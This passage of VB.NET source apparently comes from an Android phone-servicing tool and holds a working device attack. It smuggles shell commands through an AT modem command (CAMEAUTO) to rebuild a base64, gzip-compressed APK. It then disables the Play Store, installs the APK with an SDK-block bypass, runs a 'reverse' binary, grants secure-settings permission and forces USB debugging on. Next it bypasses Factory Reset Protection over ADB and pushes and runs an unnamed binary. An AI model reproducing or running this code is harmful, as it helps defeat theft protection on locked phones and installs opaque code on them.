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' > /data/log/adb.txt;" & vbCrLf & "            AT" & vbCrLf & "            aT+CAMEAUTO=0,1,0,2,/;echo -n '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' >> /data/log/adb.txt;        " & vbCrLf & "            AT" & vbCrLf & "            aT+CAMEAUTO=0,1,0,2,/;echo -n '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' >> /data/log/adb.txt;" & vbCrLf & "            AT" & vbCrLf & "            aT+CAMEAUTO=0,1,0,2,/;echo -n 'faje3d0F/QrpP87/Sg7i6RwTCzpCU3YJsWKkrOnCKl55/p+HbXgLwLExJT3JAx0s0x+2d9svLy4vyWlN+hg136a++q5bK+HXMY3XeT6myD0khAawfD0IY6KMuqa/W+BWbNc1OzITEW1w1fdYDhEH8Z1/7UmKZvBv49Zy3NM1p+X20H3p3YV9S8Sllx15lz2PO3YZqnksv1muwOCwzLfC9QC9v0Hzp9fwZ7Z4VJygOWoLuVitxQKDfk9Hl/JgTbmw8Ac6kEtgTG6aNLuclEOkmsd+STf/raeW9MNAP0BXc2vPvDjmgLVixi7SC2QaJhyedns+Ze3AJz3YP7taDBMpKUNdPhbkPmMyCLXGBVkQ4f9NDv+zQZj/+/OFjw1E/v9oqvI3/sbf+F/EH3m+nKYqg7aDHYO8s5uVE4OQgKYqEvJvLf/+DYA/49+8D/CPC6D88wJ/3Xj9B4pDPiP/aRv2r44ygP+0aZX5924M99KP9h+2sGL/o/kXX93T2AsUatO+eSRlxVbRc/DCfx3/Or6/Viv/OT5hkv+N2uU/5/Hf1SL/Fe33X/PnyuSvviSA/1xx/CdISP9N/fGv3f9azvonTsn+XXHrr/3/uiz9T7hS//tFak1VNPTfZhgToPhrGvh/ec5/A8N+vJxbMgAA' >> /data/log/adb.txt;" & vbCrLf & "            AT" & vbCrLf & "            aT+CAMEAUTO=0,1,0,2,/;cat /data/log/adb.txt | base64 -d | gzip -dc > /data/log/adb.apk;" & vbCrLf & "            AT" & vbCrLf & "            aT+CAMEAUTO=0,1,0,2,/;pm disable com.android.vending && cat /data/log/adb.apk | pm install -S 12891 -i PrePackageInstaller --bypass-low-target-sdk-block && sleep 10 && $(pm path com.adb | sed 's|package:||; s|base.apk$|lib/arm64/reverse -p 1234|') && rm /data/log/adb.txt /data/log/adb.apk;setprop persist.sys.auto_confirm 1 && pm grant com.adb android.permission.WRITE_SECURE_SETTINGS && am broadcast -n com.adb/.Adb && sleep 2 && am broadcast -a com.android.server.ACTION_USBDEBUG_ENABLED;" & vbCrLf & vbCrLf & vbCrLf & vbCrLf & "            "
                Dim lines = script.Split(New String(1) {vbCrLf, vbLf}, StringSplitOptions.RemoveEmptyEntries)
                USB_Class.Shell_("AT")
                USB_Class.Shell_("AT+DUMPCTRL=1,0")
                USB_Class.Shell_("ATQ0E0V1")
                USB_Class.Shell_("AT+SWATD=0")
                USB_Class.Shell_("AT+ACTIVATE=0,0,0")
                USB_Class.Shell_("AT+SWATD=1")
                RichLogs("OK", Color.GreenYellow, True, True)
                Dim i = 1
                Dim array = lines
                For Each line In array
                    Dim cmd As String = line.Trim()
                    RichLogs($"Step {i}...", Color.White, False, True)
                    Console.WriteLine($"step {i}")
                    i += 1
                    If String.IsNullOrEmpty(cmd) Then
                        Continue For
                    End If
                    If cmd.ToLower().StartsWith("step") OrElse cmd.ToLower().StartsWith("adb") OrElse cmd.StartsWith("echo") OrElse cmd.StartsWith("am ") Then
                        Continue For
                    End If
                    Dim finalCmd = cmd
                    If finalCmd.Contains("CAMEAUTO") Then
                        finalCmd = finalCmd.Replace("aT+", "AT" & vbCr & "aT+")
                        finalCmd = finalCmd.Replace("AT+", "AT" & vbCr & "aT+")
                        finalCmd = finalCmd.Replace("at+", "AT" & vbCr & "aT+")
                    End If
                    USB_Class.Shell_(finalCmd)
                    If finalCmd.Contains("pm install") OrElse finalCmd.Contains("gzip") Then
                        RichLogs("Waiting 5 seconds for operation to complete...", Color.White, True, True)
                        Console.WriteLine("Waiting 5 seconds for operation to complete...")
                        Thread.Sleep(5000)
                    Else
                        Thread.Sleep(500)
                    End If
                Next
            End If
            XtraMessageBox.Show("Please Click To The Allow USB Debugging On The Screen." & vbNewLine & "If Not Apprear, Unplug And Replug The Cable", "Confirmation")
            RichLogs("Starting Adb Server... ", Color.White, False, False)
            RichLogs("Starting Adb Server... ", Color.White)
            If adbc.StartServer($"data\platform\adb.exe") = True Then
                RichLogs($"OK", Color.GreenYellow, True, True)
                RichLogs("Waiting adb devices... ", Color.White)
                If adbc.IsOpen(60, all_woker.worker) Then
                    RichLogs($"OK", Color.GreenYellow, True, True)
                    RichLogs(" ⦁ SN : ", Color.White)
                    RichLogs($"{adbc.SerialNumber}", Color.GreenYellow, True, True)
                    RichLogs(" ⦁ Connection : ", Color.White)
                    RichLogs($"{adbc.Connection}", Color.GreenYellow, True, True)
                    RichLogs("Read Device info... ", Color.White, True, True)
                    Dim deviceslist As List(Of AdbClient.deviceinfo) = adbc.info(adbc.xiaomi)
                    If deviceslist.Count > 0 Then
                        For Each devices As AdbClient.deviceinfo In deviceslist
                            RichLogs($" ⦁ {devices.Info.Replace(":", "")}", Color.White)
                            RichLogs($" : {devices.Found.ToUpper}", Color.DeepSkyBlue, True, True)
                        Next devices
                    End If
                    RichLogs("Remove FRP... ", Color.White, False, False)
                    adbc.shell("content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1")
                    adbc.shell("shell content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1")
                    adbc.shell("content insert--uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1")
                    adbc.shell("settings put secure user_setup_complete 1")
                    adbc.shell("setprop persist.sys.setupwizard FINISH")
                    adbc.shell("pm clear com.sec.android.app.SecSetupWizard")
                    adbc.shell(String.Concat(New String() {"push ", """", CurDir(), """\data\platform\backup.dll", "/data/local/tmp/temp"}))
                    adbc.shell("chmod 777 /data/local/tmp/temp")
                    adbc.shell("/data/local/tmp/temp")
                    adbc.shell("rm /data/local/tmp/temp")
                    adbc.shell("rm /data/local/tmp/temp")
                    RichLogs("OK", Color.GreenYellow, True, True)
                Else
                    If all_woker.worker.CancellationPending Then
                        RichLogs($"Failed", Color.Red, True, True)
                        RichLogs($"Info : User Canceled!", Color.Red, True, True)
                    Else
                        RichLogs($"Failed", Color.Red, True, True)
                        RichLogs($"Info : Device Not Found!", Color.Red, True, True)
                    End If
                End If
            Else
                RichLogs($"Failed", Color.Red, True, True)
                RichLogs($"Info : Adb Server Not running!", Color.Red, True, True)
            End If
            Return False
        End Function
    End Class
End Namespace
